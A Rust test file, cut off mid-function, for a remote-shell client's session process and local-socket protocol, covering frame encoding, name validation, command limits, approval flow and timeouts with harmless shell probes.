//! The session process and its local socket against the real host core over
//! in-memory streams, with the real shells of the system.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    clippy::disallowed_methods
)]

use std::path::{Path, PathBuf};
use std::process::ExitCode;
use std::time::{Duration, SystemTime};

use data_encoding::{BASE64, HEXLOWER};
use futures_util::StreamExt;
use proptest::collection::vec;
use proptest::prelude::*;
use reach_client::ipc::frame::{ErrorKind, Reply, Request, State, decode, decode_reply, encode};
use reach_client::ipc::{IpcError, LocalSockets, Replies, validate_name};
use reach_client::{ConnectError, DaemonArgs, DaemonError, DeviceKey, Exit, TunnelError};
use reach_host::{
    Connector, ConnectorError, Decision, Host, HostConfig, HostEvent, HostEvents, HostHandle,
};
use reach_proto::code::VerificationCode;
use reach_proto::ids::{HostKeyFingerprint, OneTimeSecret, RelayUrl};
use reach_proto::invite::Invite;
use reach_proto::limits::{
    MAX_COMMAND_LEN, MAX_COMMAND_TIMEOUT, MAX_CONCURRENT_COMMANDS, MAX_ENDED_NOTE_LEN,
    MAX_IPC_CONNECTIONS, MAX_IPC_MESSAGE, MAX_LOG_PATH_LEN, MAX_TRANSFER_PATH_LEN,
};
use reach_proto::transfer::{Failure, HostInfo};
use russh::keys::key::safe_rng;
use russh::keys::{Algorithm, HashAlg, PrivateKey, PublicKey};
use russh::{MethodKind, MethodSet};
use sha2::{Digest, Sha256};
use tempfile::TempDir;
use tokio::io::DuplexStream;
use tokio::sync::{mpsc, oneshot, watch};
use tokio::task::JoinHandle;
use tokio::time::timeout;

const PATIENCE: Duration = Duration::from_secs(60);
const LABEL: &str = "anna@laptop";

/// The text for the native shell of this system.
fn native<'a>(unix: &'a str, powershell: &'a str) -> &'a str {
    if cfg!(windows) { powershell } else { unix }
}

fn hello() -> &'static str {
    native(
        "printf out; printf err >&2; exit 3",
        "[Console]::Out.Write('out'); [Console]::Error.Write('err'); exit 3",
    )
}

/// Says that it runs and then takes a moment to end.
fn slow() -> &'static str {
    native(
        "echo up; sleep 2; echo done",
        "[Console]::Out.WriteLine('up'); Start-Sleep 2; [Console]::Out.WriteLine('done')",
    )
}

/// Far more output than the session process keeps for a client that does not
/// read.
fn flood() -> &'static str {
    native(
        "head -c 33554432 /dev/zero",
        "$o = [Console]::OpenStandardOutput(); $b = New-Object byte[] 65536; \
         1..512 | ForEach-Object { $o.Write($b, 0, $b.Length) }; $o.Flush()",
    )
}

struct Streams(mpsc::Receiver<DuplexStream>);

impl Connector for Streams {
    type Stream = DuplexStream;

    async fn next(&mut self) -> Result<DuplexStream, ConnectorError> {
        self.0.recv().await.ok_or(ConnectorError::Closed)
    }
}

struct Rig {
    handle: HostHandle,
    events: HostEvents,
    connector: mpsc::Sender<DuplexStream>,
    invite: String,
    dir: TempDir,
}

impl Rig {
    async fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let config = HostConfig {
            relay: RelayUrl::parse("ws://127.0.0.1:1").unwrap(),
            access_token: None,
            audit_dir: dir.path().join("host"),
            command_files: Some(dir.path().join("command_files")),
        };
        let (connector, streams) = mpsc::channel(4);
        let (handle, mut events) = Host::start_with(config, Streams(streams)).await.unwrap();
        let invite = match next(&mut events).await {
            HostEvent::InviteReady { invite, .. } => invite.to_string(),
            other => panic!("expected the invite, got {other:?}"),
        };
        Self {
            handle,
            events,
            connector,
            invite,
            dir,
        }
    }

    /// Where the local sockets of this test are.
    fn sockets(&self) -> LocalSockets {
        LocalSockets::at(&self.dir.path().join("run"))
    }

    fn key(&self) -> DeviceKey {
        DeviceKey::load_or_create(&self.dir.path().join("device_key")).unwrap()
    }

    /// Starts a session process as `name` and returns what it told `ready`.
    async fn start(
        &self,
        sockets: &LocalSockets,
        name: &str,
    ) -> (Result<VerificationCode, DaemonError>, JoinHandle<ExitCode>) {
        let (near, far) = tokio::io::duplex(64 * 1024);
        self.start_over(sockets, name, near, far).await
    }

    /// [`start`](Self::start) over a connection whose ends are `near`, for the
    /// session process, and `far`, for the host.
    async fn start_over(
        &self,
        sockets: &LocalSockets,
        name: &str,
        near: DuplexStream,
        far: DuplexStream,
    ) -> (Result<VerificationCode, DaemonError>, JoinHandle<ExitCode>) {
        let connector = self.connector.clone();
        let dial = async move {
            connector.send(far).await.unwrap();
            Ok::<_, TunnelError>(near)
        };
        let args = DaemonArgs {
            name: name.to_owned(),
            label: LABEL.to_owned(),
            audit_dir: self.dir.path().join("helper"),
        };
        let invite = Invite::decode(&self.invite).unwrap();
        let key = self.key();
        let sockets = sockets.clone();
        let (told, ready) = oneshot::channel();
        let daemon = tokio::spawn(async move {
            sockets
                .serve(args, invite, key, dial, |result| {
                    let _ = told.send(result);
                })
                .await
        });
        let result = timeout(PATIENCE, ready).await.unwrap().expect("ready");
        (result, daemon)
    }

    async fn pending(&mut self, name: &str) -> (VerificationCode, JoinHandle<ExitCode>) {
        let sockets = self.sockets();
        let (code, daemon) = self.start(&sockets, name).await;
        assert!(matches!(
            next(&mut self.events).await,
            HostEvent::ApprovalRequested { .. }
        ));
        (code.expect("a code"), daemon)
    }

    async fn active(&mut self, name: &str) -> JoinHandle<ExitCode> {
        let sockets = self.sockets();
        self.active_on(&sockets, name).await
    }

    /// An approved session process that serves `sockets`.
    async fn active_on(&mut self, sockets: &LocalSockets, name: &str) -> JoinHandle<ExitCode> {
        let (code, daemon) = self.start(sockets, name).await;
        self.approve(sockets, name, code.expect("a code")).await;
        daemon
    }

    async fn approve(&mut self, sockets: &LocalSockets, name: &str, code: VerificationCode) {
        assert!(matches!(
            next(&mut self.events).await,
            HostEvent::ApprovalRequested { .. }
        ));
        self.handle.decide(Decision::Code(code)).await;
        assert_eq!(
            all(sockets, name, Request::Wait).await,
            vec![Reply::Approved]
        );
        assert!(matches!(
            next(&mut self.events).await,
            HostEvent::SessionActive { .. }
        ));
    }

    /// Reads host events until one command has finished.
    async fn command_finished(&mut self) {
        while !matches!(
            next(&mut self.events).await,
            HostEvent::CommandFinished { .. }
        ) {}
    }

    /// The exit codes of the finished commands in the helper's log.
    fn helper_exits(&self) -> Vec<String> {
        let dir = self.dir.path().join("helper");
        let file = std::fs::read_dir(dir)
            .unwrap()
            .next()
            .unwrap()
            .unwrap()
            .path();
        std::fs::read_to_string(file)
            .unwrap()
            .lines()
            .filter(|line| line.contains("command_finished"))
            .map(|line| {
                let record: serde_json::Value = serde_json::from_str(line).unwrap();
                record.to_string()
            })
            .collect()
    }
}

async fn next(events: &mut HostEvents) -> HostEvent {
    timeout(PATIENCE, events.recv())
        .await
        .expect("an event in time")
        .expect("an event")
}

async fn all(sockets: &LocalSockets, name: &str, request: Request) -> Vec<Reply> {
    timeout(PATIENCE, async {
        let mut replies = sockets.request(name, request).await.expect("a connection");
        let mut all = Vec::new();
        while let Some(reply) = replies.next().await {
            all.push(reply.expect("a reply"));
        }
        all
    })
    .await
    .expect("the request is answered")
}

/// Reads a given-up client's replies to their end, which carries no result.
async fn lost_without_a_result(replies: &mut Replies) {
    let last = timeout(PATIENCE, async {
        loop {
            match replies.next().await {
                Some(Ok(Reply::Out { .. })) => {}
                other => break other,
            }
        }
    })
    .await
    .expect("the replies end");
    assert!(matches!(last, Some(Err(IpcError::Lost))), "{last:?}");
}

fn exec(text: &str) -> Request {
    Request::Exec {
        shell: None,
        text: text.to_owned(),
        timeout_secs: 60,
    }
}

fn push(local: &Path, remote: &str, force: bool) -> Request {
    Request::Push {
        local: local.to_owned(),
        remote: remote.to_owned(),
        force,
    }
}

fn pull(remote: &str, local: &Path, force: bool) -> Request {
    Request::Pull {
        remote: remote.to_owned(),
        local: local.to_owned(),
        force,
    }
}

/// Sends a request on a connection that is there already and reads its last
/// reply.
#[cfg(unix)]
async fn ask(
    mut connection: impl tokio::io::AsyncRead + tokio::io::AsyncWrite + Unpin,
    request: &Request,
) -> Reply {
    use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};

    connection
        .write_all(&encode(request).unwrap())
        .await
        .unwrap();
    timeout(PATIENCE, async {
        let length = connection.read_u32().await.unwrap();
        let mut frame = length.to_be_bytes().to_vec();
        frame.resize(4 + usize::try_from(length).unwrap(), 0);
        connection.read_exact(&mut frame[4..]).await.unwrap();
        decode_reply(&frame).unwrap()
    })
    .await
    .expect("a reply")
}

/// Standard output, standard error and the last reply of a command.
async fn run(sockets: &LocalSockets, name: &str, text: &str) -> (Vec<u8>, Vec<u8>, Reply) {
    let mut replies = all(sockets, name, exec(text)).await;
    let last = replies.pop().expect("a last reply");
    let (mut stdout, mut stderr) = (Vec::new(), Vec::new());
    for reply in replies {
        let Reply::Out {
            stderr: error,
            data,
        } = reply
        else {
            panic!("expected output, got {reply:?}");
        };
        let bytes = BASE64.decode(data.as_bytes()).unwrap();
        if error {
            stderr.extend(bytes);
        } else {
            stdout.extend(bytes);
        }
    }
    (stdout, stderr, last)
}

fn error_kind(replies: &[Reply]) -> ErrorKind {
    match replies {
        [Reply::Error { kind, .. }] => *kind,
        other => panic!("expected one error, got {other:?}"),
    }
}

async fn ended(daemon: JoinHandle<ExitCode>) {
    let _ = timeout(PATIENCE, daemon)
        .await
        .expect("the session process exits")
        .expect("no panic");
}

/// Waits until no session is listed. A Unix socket is gone by the time its
/// session process has ended. A named pipe lasts until the last reply has left
/// it, which Windows sees to in the background and tells nobody about.
async fn none_listed(sockets: &LocalSockets) {
    timeout(PATIENCE, async {
        while !sockets.list_sessions().unwrap().is_empty() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the name is given up");
}

proptest! {
    #[test]
    fn frame_decoder_never_panics(bytes in vec(any::<u8>(), 0..4096)) {
        let _ = decode(&bytes);
    }

    #[test]
    fn frame_decoder_never_panics_on_a_framed_body(body in vec(any::<u8>(), 0..4096)) {
        let mut frame = u32::try_from(body.len()).unwrap().to_be_bytes().to_vec();
        frame.extend(body);
        let _ = decode(&frame);
    }
}

fn framed(json: &str) -> Vec<u8> {
    let mut frame = u32::try_from(json.len()).unwrap().to_be_bytes().to_vec();
    frame.extend_from_slice(json.as_bytes());
    frame
}

#[test]
fn frames_round_trip() {
    for request in [
        Request::Status,
        Request::Wait,
        exec("echo hi"),
        push(Path::new("/a b"), "C:\\b", true),
        pull("b", Path::new("/a"), false),
        Request::Info,
        Request::Log,
        Request::Disconnect,
    ] {
        assert_eq!(decode(&encode(&request).unwrap()).unwrap(), request);
    }
}

#[test]
fn each_kind_of_error_has_its_own_word() {
    for (kind, word) in [
        (ErrorKind::NotActive, "not_active"),
        (ErrorKind::Refused, "refused"),
        (ErrorKind::Busy, "busy"),
        (ErrorKind::Lost, "lost"),
        (ErrorKind::BadRequest, "bad_request"),
    ] {
        let json = format!(r#"{{"ev":"error","kind":"{word}","message":"why"}}"#);
        let reply = Reply::Error {
            kind,
            message: "why".to_owned(),
        };
        assert_eq!(encode(&reply).unwrap(), framed(&json));
        assert_eq!(decode_reply(&framed(&json)).unwrap(), reply);
    }
    let unknown = r#"{"ev":"error","kind":"tired","message":"why"}"#;
    assert!(decode_reply(&framed(unknown)).is_err());
}

#[test]
fn replies_to_transfers_and_questions_round_trip() {
    let info = r#"{"version":"1","os":"linux","arch":"x","release":null,"user":"anna","elevated":false,"default_shell":"sh","shells":["sh"]}"#;
    let info: HostInfo = serde_json::from_str(info).unwrap();
    for (reply, json) in [
        (
            Reply::Transferred {
                size: 3,
                sha256: "ab".repeat(32),
                replaced: true,
            },
            format!(
                r#"{{"ev":"transferred","size":3,"sha256":"{}","replaced":true}}"#,
                "ab".repeat(32)
            ),
        ),
        (
            Reply::Failed {
                local: true,
                reason: Failure::NoSpace,
            },
            r#"{"ev":"failed","local":true,"reason":"no_space"}"#.to_owned(),
        ),
    ] {
        assert_eq!(encode(&reply).unwrap(), framed(&json));
        assert_eq!(decode_reply(&framed(&json)).unwrap(), reply);
    }
    let reply = Reply::Info { info };
    assert_eq!(decode_reply(&encode(&reply).unwrap()).unwrap(), reply);
}

/// It is printed by whoever reads it.
#[test]
fn a_transferred_reply_whose_digest_is_none_is_not_read() {
    let good = "0123456789abcdef".repeat(4);
    let reply = |sha256: &str| {
        let json =
            format!(r#"{{"ev":"transferred","size":3,"sha256":"{sha256}","replaced":true}}"#);
        decode_reply(&framed(&json))
    };
    assert!(reply(&good).is_ok());
    for bad in [
        "",
        "ab",
        &good[1..],
        &format!("{good}0"),
        &good.to_uppercase(),
        &good.replace('0', "g"),
        &good.replace('0', " "),
        &good.replace('0', "\\u001b"),
        &good.replace("01", "\u{e9}"),
    ] {
        assert!(matches!(reply(bad), Err(IpcError::Protocol)), "{bad:?}");
    }
}

/// The path is opened and the hash compared by whoever reads them.
#[test]
fn a_log_reply_without_a_usable_path_or_hash_is_not_read() {
    let good = "0123456789abcdef".repeat(4);
    let counted = |path: &str, records: &str, hash: &str| {
        let json = format!(
            r#"{{"ev":"log","path":"{path}","records":{records},"last_line":"{hash}","closed":false}}"#
        );
        decode_reply(&framed(&json))
    };
    let reply = |path: &str, hash: &str| counted(path, "1", hash);
    assert!(counted("/a", &u64::MAX.to_string(), &good).is_ok());
    for records in ["0", "-1", "1.5", "null", "18446744073709551616"] {
        let read = counted("/a", records, &good);
        assert!(matches!(read, Err(IpcError::Protocol)), "{records}");
    }
    assert!(reply("/a", &good).is_ok());
    let longest = "a".repeat(MAX_LOG_PATH_LEN);
    assert!(reply(&longest, &good).is_ok());
    for path in ["", "/a\\u0000b", "\\ud800", &format!("{longest}a")] {
        assert!(matches!(reply(path, &good), Err(IpcError::Protocol)));
    }
    for hash in ["", "ab", &good[1..], &good.to_uppercase()] {
        assert!(matches!(reply("/a", hash), Err(IpcError::Protocol)));
    }
    // Whether there is more to come is never guessed.
    for closed in ["", r#","closed":null"#, r#","closed":1"#] {
        let json =
            format!(r#"{{"ev":"log","path":"/a","records":1,"last_line":"{good}"{closed}}}"#);
        let read = decode_reply(&framed(&json));
        assert!(matches!(read, Err(IpcError::Protocol)), "{closed}");
    }
    // Bytes that are no UTF-8.
    let mut frame = framed(&format!(
        r#"{{"ev":"log","path":"/ab","records":1,"last_line":"{good}","closed":false}}"#
    ));
    assert!(decode_reply(&frame).is_ok());
    let at = frame.windows(3).position(|bytes| bytes == b"/ab").unwrap();
    frame[at + 1] = 0xff;
    assert!(matches!(decode_reply(&frame), Err(IpcError::Protocol)));
}

#[test]
fn frame_over_limit_is_refused() {
    let over = u32::try_from(MAX_IPC_MESSAGE + 1).unwrap().to_be_bytes();
    assert!(matches!(decode(&over), Err(IpcError::TooLong)));
    assert!(matches!(
        encode(&exec(&"a".repeat(MAX_IPC_MESSAGE))),
        Err(IpcError::TooLong)
    ));
}

#[test]
fn a_frame_of_exactly_the_limit_is_taken_and_one_byte_more_is_not() {
    // What is around the text, without the four bytes of the length.
    let around = encode(&exec("")).unwrap().len() - 4;
    let longest = exec(&"a".repeat(MAX_IPC_MESSAGE - around));
    let frame = encode(&longest).unwrap();
    assert_eq!(frame.len(), 4 + MAX_IPC_MESSAGE);
    assert_eq!(decode(&frame).unwrap(), longest);
    let over = exec(&"a".repeat(MAX_IPC_MESSAGE - around + 1));
    assert!(matches!(encode(&over), Err(IpcError::TooLong)));
    // The same from somebody who does not count.
    let mut frame = serde_json::to_vec(&over).unwrap();
    assert_eq!(frame.len(), MAX_IPC_MESSAGE + 1);
    let length = u32::try_from(frame.len()).unwrap().to_be_bytes();
    frame.splice(..0, length);
    assert!(matches!(decode(&frame), Err(IpcError::TooLong)));
}

/// JSON writes a control character as six bytes, the most a command byte can
/// become.
#[test]
fn the_longest_command_fits_a_frame() {
    let request = exec(&"\u{1}".repeat(MAX_COMMAND_LEN));
    let frame = encode(&request).unwrap();
    assert!(frame.len() > 6 * MAX_COMMAND_LEN);
    assert_eq!(decode(&frame).unwrap(), request);
}

#[tokio::test]
async fn a_command_over_the_limit_is_refused_and_the_limit_named() {
    let dir = tempfile::tempdir().unwrap();
    let sockets = LocalSockets::at(&dir.path().join("run"));
    let request = exec(&"a".repeat(MAX_COMMAND_LEN + 1));
    let error = sockets.request("one", request).await.map(drop).unwrap_err();
    assert!(matches!(error, IpcError::CommandTooLong), "{error:?}");
    assert!(error.to_string().contains(&MAX_COMMAND_LEN.to_string()));
    // The longest one would be sent if there were a session.
    let request = exec(&"a".repeat(MAX_COMMAND_LEN));
    let error = sockets.request("one", request).await.map(drop).unwrap_err();
    assert!(matches!(error, IpcError::NoSession), "{error:?}");
}

#[test]
fn unknown_request_fields_are_refused() {
    for json in [
        r#"{"op":"status","extra":1}"#,
        r#"{"op":"wait","extra":1}"#,
        r#"{"op":"disconnect","extra":1}"#,
        r#"{"op":"exec","shell":null,"text":"x","timeout_secs":1,"extra":1}"#,
        r#"{"op":"push","local":"/a","remote":"b","force":true,"extra":1}"#,
        r#"{"op":"pull","remote":"b","local":"/a","force":true,"extra":1}"#,
        r#"{"op":"info","extra":1}"#,
        r#"{"op":"push","local":"/a","remote":"b"}"#,
        r#"{"op":"pull","remote":"b","force":true}"#,
        r#"{"op":"nonsense"}"#,
    ] {
        assert!(
            matches!(decode(&framed(json)), Err(IpcError::Protocol)),
            "{json}"
        );
    }
    assert!(decode(&framed(r#"{"op":"status"}"#)).is_ok());
}

#[test]
fn names_are_validated() {
    for bad in [
        "",
        "A",
        "a/b",
        "a\\b",
        "..",
        "a.b",
        "a b",
        "ä",
        &"a".repeat(33),
    ] {
        assert!(
            matches!(validate_name(bad), Err(IpcError::BadName)),
            "{bad:?}"
        );
    }
    for good in ["a", "host-1a2b", &"a".repeat(32)] {
        assert!(validate_name(good).is_ok(), "{good:?}");
    }
}

#[tokio::test]
async fn every_function_validates_the_name_itself() {
    let dir = tempfile::tempdir().unwrap();
    let sockets = LocalSockets::at(&dir.path().join("run"));
    assert!(matches!(
        sockets.request("../x", Request::Status).await.map(drop),
        Err(IpcError::BadName)
    ));
    assert!(matches!(
        sockets.resolve(Some("../x")),
        Err(IpcError::BadName)
    ));
    let rig = Rig::new().await;
    let (result, daemon) = rig.start(&sockets, "../x").await;
    assert!(matches!(result, Err(DaemonError::Ipc(IpcError::BadName))));
    ended(daemon).await;
}

#[tokio::test]
async fn status_wait_exec_disconnect_round_trip() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (code, daemon) = rig.pending("one").await;
    assert_eq!(
        all(&sockets, "one", Request::Status).await,
        vec![Reply::Status {
            state: State::Pending,
            code: code.to_string(),
            host_label: String::new(),
        }]
    );
    let waiting = tokio::spawn({
        let sockets = sockets.clone();
        async move { all(&sockets, "one", Request::Wait).await }
    });
    rig.handle.decide(Decision::Code(code)).await;
    assert_eq!(waiting.await.unwrap(), vec![Reply::Approved]);
    assert!(matches!(
        next(&mut rig.events).await,
        HostEvent::SessionActive { .. }
    ));
    assert!(matches!(
        all(&sockets, "one", Request::Status).await[..],
        [Reply::Status {
            state: State::Active,
            ..
        }]
    ));

    let (stdout, stderr, last) = run(&sockets, "one", hello()).await;
    assert_eq!(stdout, b"out");
    assert_eq!(stderr, b"err");
    assert_eq!(
        last,
        Reply::Exit {
            exit: Exit::Code(3)
        }
    );
    assert_eq!(sockets.list_sessions().unwrap(), ["one"]);
    assert_eq!(sockets.resolve(None).unwrap(), "one");
    for timeout_secs in [0, u32::MAX] {
        let request = Request::Exec {
            shell: None,
            text: hello().to_owned(),
            timeout_secs,
        };
        assert_eq!(
            error_kind(&all(&sockets, "one", request).await),
            ErrorKind::Refused
        );
    }

    assert_eq!(
        all(&sockets, "one", Request::Disconnect).await,
        vec![Reply::Done]
    );
    ended(daemon).await;
}

#[tokio::test]
async fn exec_while_pending_is_not_active() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    assert_eq!(
        error_kind(&all(&sockets, "one", exec(hello())).await),
        ErrorKind::NotActive
    );
    assert_eq!(
        all(&sockets, "one", Request::Disconnect).await,
        vec![Reply::Done]
    );
    ended(daemon).await;
}

#[tokio::test]
async fn disconnect_while_pending_ends_a_wait_and_the_session_on_the_host() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let mut waiting = sockets.request("one", Request::Wait).await.unwrap();
    assert_eq!(
        all(&sockets, "one", Request::Disconnect).await,
        vec![Reply::Done]
    );
    assert!(matches!(
        timeout(PATIENCE, waiting.next()).await.unwrap(),
        Some(Ok(Reply::Error {
            kind: ErrorKind::NotActive,
            ..
        }))
    ));
    ended(daemon).await;
    while !matches!(next(&mut rig.events).await, HostEvent::SessionEnded { .. }) {}
}

#[tokio::test]
async fn a_denial_reaches_wait_as_refused() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    let mut waiting = sockets.request("one", Request::Wait).await.unwrap();
    // The session process takes the request before the host decides.
    assert_eq!(all(&sockets, "one", Request::Status).await.len(), 1);
    rig.handle.decide(Decision::Deny).await;
    assert!(matches!(
        timeout(PATIENCE, waiting.next()).await.unwrap(),
        Some(Ok(Reply::Error {
            kind: ErrorKind::Refused,
            ..
        }))
    ));
    ended(daemon).await;
    none_listed(&sockets).await;
}

#[tokio::test]
async fn a_failed_connect_reaches_ready_and_leaves_no_socket() {
    let rig = Rig::new().await;
    let sockets = rig.sockets();
    let args = DaemonArgs {
        name: "one".to_owned(),
        label: LABEL.to_owned(),
        audit_dir: rig.dir.path().join("helper"),
    };
    let dial = async { Err::<DuplexStream, _>(TunnelError::NoHost) };
    let mut told = None;
    let _ = sockets
        .serve(
            args,
            Invite::decode(&rig.invite).unwrap(),
            rig.key(),
            dial,
            |result| told = Some(result),
        )
        .await;
    assert!(matches!(
        told,
        Some(Err(DaemonError::Connect(ConnectError::Tunnel(
            TunnelError::NoHost
        ))))
    ));
    assert!(matches!(sockets.resolve(None), Err(IpcError::NoSession)));
}

#[tokio::test]
async fn a_shutdown_ends_a_session_process_that_is_still_dialling() {
    let rig = Rig::new().await;
    let sockets = rig.sockets();
    let args = DaemonArgs {
        name: "one".to_owned(),
        label: LABEL.to_owned(),
        audit_dir: rig.dir.path().join("helper"),
    };
    let mut told = None;
    let ended = timeout(
        PATIENCE,
        sockets.serve_until(
            args,
            Invite::decode(&rig.invite).unwrap(),
            rig.key(),
            std::future::pending::<Result<DuplexStream, TunnelError>>(),
            async {},
            |result| told = Some(result),
        ),
    )
    .await;
    assert!(ended.is_ok());
    assert!(matches!(told, Some(Err(DaemonError::Stopped))));
    assert!(matches!(sockets.resolve(None), Err(IpcError::NoSession)));
}

/// Without a local client: the socket is not the way in.
#[tokio::test]
async fn a_shutdown_ends_an_active_session_on_the_host() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (near, far) = tokio::io::duplex(64 * 1024);
    let connector = rig.connector.clone();
    let dial = async move {
        connector.send(far).await.unwrap();
        Ok::<_, TunnelError>(near)
    };
    let args = DaemonArgs {
        name: "one".to_owned(),
        label: LABEL.to_owned(),
        audit_dir: rig.dir.path().join("helper"),
    };
    let invite = Invite::decode(&rig.invite).unwrap();
    let key = rig.key();
    let (told, ready) = oneshot::channel();
    let (stop, stopped) = oneshot::channel::<()>();
    let served = sockets.clone();
    let daemon = tokio::spawn(async move {
        served
            .serve_until(
                args,
                invite,
                key,
                dial,
                async {
                    let _ = stopped.await;
                },
                |result| {
                    let _ = told.send(result);
                },
            )
            .await
    });
    let code = timeout(PATIENCE, ready).await.unwrap().unwrap().unwrap();
    assert!(matches!(
        next(&mut rig.events).await,
        HostEvent::ApprovalRequested { .. }
    ));
    rig.handle.decide(Decision::Code(code)).await;
    assert_eq!(
        all(&sockets, "one", Request::Wait).await,
        vec![Reply::Approved]
    );
    stop.send(()).unwrap();
    while !matches!(next(&mut rig.events).await, HostEvent::SessionEnded { .. }) {}
    ended(daemon).await;
    none_listed(&sockets).await;
    assert_note(
        &sockets,
        ErrorKind::NotActive,
        "the session process was told to stop",
    );
}

#[tokio::test]
async fn exec_with_no_session_says_so() {
    let dir = tempfile::tempdir().unwrap();
    let sockets = LocalSockets::at(&dir.path().join("run"));
    assert!(matches!(sockets.resolve(None), Err(IpcError::NoSession)));
    let error = sockets
        .request("one", exec(hello()))
        .await
        .map(drop)
        .unwrap_err();
    assert!(matches!(error, IpcError::NoSession), "{error:?}");
    assert!(error.to_string().contains("reachshell connect"));
}

#[tokio::test]
async fn resolve_with_two_sessions_is_ambiguous_and_lists_them() {
    let mut first = Rig::new().await;
    let second = Rig::new().await;
    let sockets = first.sockets();
    let (_, one) = first.pending("one").await;
    let (result, two) = second.start(&sockets, "two").await;
    result.expect("a code");
    match sockets.resolve(None) {
        Err(IpcError::Ambiguous(names)) => assert_eq!(names, ["one", "two"]),
        other => panic!("expected two sessions, got {other:?}"),
    }
    assert_eq!(sockets.resolve(Some("two")).unwrap(), "two");
    for (name, daemon) in [("one", one), ("two", two)] {
        all(&sockets, name, Request::Disconnect).await;
        ended(daemon).await;
    }
}

#[tokio::test]
async fn live_socket_is_not_taken_over() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let daemon = rig.active("one").await;

    let other = Rig::new().await;
    let (result, second) = other.start(&sockets, "one").await;
    assert!(matches!(result, Err(DaemonError::Ipc(IpcError::NameInUse))));
    ended(second).await;

    let (stdout, _, _) = run(&sockets, "one", hello()).await;
    assert_eq!(stdout, b"out");
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
}

/// The name is free again after a session process, also one that left its
/// socket file behind.
#[tokio::test]
async fn stale_socket_is_replaced() {
    let mut rig = Rig::new().await;
    let sockets = rig.sockets();
    let (_, daemon) = rig.pending("one").await;
    all(&sockets, "one", Request::Disconnect).await;
    ended(daemon).await;
    // As after a crash: the socket and the lock file are there, nothing holds
    // them. A named pipe cannot be left behind.
    #[cfg(unix)]
    {
        let path = rig.dir.path().join("run/one");
        // Bound and never listened on. A listener that is dropped instead can
        // live on in a shell another test starts at the same moment: macOS
        // cannot create a socket that is closed on exec from the start.
        let socket = rustix::net::socket(
            rustix::net::AddressFamily::UNIX,
            rustix::net::SocketType::STREAM,
            None,
        )
        .unwrap();
        let address = rustix::net::SocketAddrUnix::new(&path).unwrap();
        rustix::net::bind(&socket, &address).unwrap();
        drop(socket);
        assert!(path.exists());
        assert!(path.with_extension("lock").exists());
        assert!(matches!(sockets.resolve(None), Err(IpcError::NoSession)));
        assert!(matches!(
            sockets.request("one", Request::Status).await.map(drop),
            Err(IpcError::NoSession)
        ));
    }

    let mut other = Rig::new().await;
    let (result, second) = other.start(&sockets, "one").await;
    result.expect("the name is free");
    assert!(matches!(
        next(&mut other.events).await,
        HostEvent::ApprovalRequested { .. }
    ));
    assert_eq!(all(&sockets, "one", Request::Status).await.len(), 1);
    all(&sockets, "one", Request::Disconnect).await;
    ended(second).await;
}

/// A session process that takes a request and then says nothing: a question
/// about the host has its time, a transfer waits for as long as the session
/// process is there.
#[cfg(unix)]
#[tokio::test(start_paused = true)]
async fn a_question_that_gets_no_reply_has_an_end_and_a_transfer_waits() {
    use reach_proto::limits::{IPC_INFO_TIMEOUT, IPC_REQUEST_TIMEOUT};

    use tokio::io::AsyncReadExt as _;

    let dir = tempfile::tempdir().unwrap();
    let sockets = LocalSockets::at(&dir.path().join("run"));
    let run = sockets.runtime_dir().unwrap();
    let listener = tokio::net::UnixListener::bind(run.join("one")).unwrap();
    let (leave, mut left) = mpsc::channel::<()>(1);
    tokio::spawn(async move {
        let mut taken = Vec::new();
        loop {
            tokio::select! {
                accepted = listener.accept() => {
                    let (mut connection, _) = accepted.unwrap();
                    let length = connection.read_u32().await.unwrap();
                    let mut request = vec![0; usize::try_from(length).unwrap()];
                    connection.read_exact(&mut request).await.unwrap();
                    taken.push(connection);
                }
                _ = left.recv() => break,
            }
        }
    });
    let since = tokio::time::Instant::now();
    let mut replies = sockets.request("one", Request::Info).await.unwrap();
    let reply = timeout(MAX_COMMAND_TIMEOUT, replies.next())
        .await
        .expect("the wait for an answer about the host has an end");
    assert!(matches!(reply, Some(Err(IpcError::Lost))), "{reply:?}");
    assert_eq!(since.elapsed().as_secs(), IPC_INFO_TIMEOUT.as_secs());

    let since = tokio::time::Instant::now();
    let mut replies = sockets.request("one", Request::Log).await.unwrap();
    let reply = timeout(MAX_COMMAND_TIMEOUT, replies.next())
        .await
        .expect("the wait for the name of the log has an end");
    assert!(matches!(reply, Some(Err(IpcError::Lost))), "{reply:?}");
    assert_eq!(since.elapsed().as_secs(), IPC_REQUEST_TIMEOUT.as_secs());

    let file = dir.path().join("file");
    for request in [push(&file, "there", false), pull("there", &file, false)] {
        let mut replies = sockets.request("one", request).await.unwrap();
        let early = timeout(MAX_COMMAND_TIMEOUT, replies.next()).await;
        assert!(early.is_err(), "{early:?}");
    }
    // The connection closing is the end of it. From here on in real time: a
    // process that another test forks at this moment holds a copy of the other
    // end until it executes its program, and the client hears of the closing
    // only then. A paused clock would not wait for that: with nothing else to
    // do it jumps to the end of the patience.
    tokio::time::resume();
    let mut replies = sockets
        .request("one", push(&file, "there", false))
        .await
        .unwrap();
    drop(leave);
    let reply = timeout(PATIENCE, replies.next()).await.unwrap();
    assert!(matches!(reply, Some(Err(IpcError::Lost))), "{reply:?}");
}

/// A socket that something listens on without taking a connection, with as many
/// waiting as it lets wait: connecting to it in the ordinary way waits too, for
/// as long as that lasts. Looking which sessions there are must not.
#[cfg(unix)]
#[tokio::test]
async fn a_socket_that_takes_no_connection_does_not_hold_up_the_listing() {
    use rustix::net::{AddressFamily, SocketAddrUnix, SocketType};

    let dir = tempfile::tempdir().unwrap();
    let sockets = LocalSockets::at(&dir.path().join("run"));
    let run = sockets.runtime_dir().unwrap();
    let address = SocketAddrUnix::new(run.join("one")).unwrap();
